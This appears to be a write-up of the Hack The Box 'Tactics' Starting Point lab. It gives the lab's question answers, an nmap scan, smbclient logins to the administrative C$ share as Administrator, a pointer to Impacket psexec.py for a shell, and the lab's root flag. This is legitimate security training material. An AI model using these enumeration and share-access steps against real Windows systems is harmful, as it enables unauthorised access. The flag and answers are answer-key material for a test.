# Hack The Box - Starting Point - Tactics


## Which Nmap switch can we use to enumerate machines when our ping ICMP packets are blocked by the Windows firewall?

- Command: sudo nmap 10.129.5.214 -sT -sV -sC -Pn -p- -oN nmap-initial-scan.txt

-Pn

## What does the 3-letter acronym SMB stand for?

Server Message Block

## What default port does SMB listen on?

445

## What command line argument do you give to smbclient to list available shares?

-L

## What character at the end of a share name indicates it's an administrative share?

- Command: smbclient -L //10.129.5.214/ -U administrator 

$

## Which Administrative share is accessible on the box that allows users to view the whole file system?

C$

## What command can we use to download the files we find on the SMB Share?

- Command: smbclient //10.129.5.214/C$ -U Administrator

get

## Which tool that is part of the Impacket collection can be used to get an interactive shell on the system?

psexec.py

## Root Flag

ls

cd Users

ls

cd Administrator

ls

cd Desktop

ls

get flag.txt

- Root Flag: f751c19eda8f61ce81827e6930a1f40c 
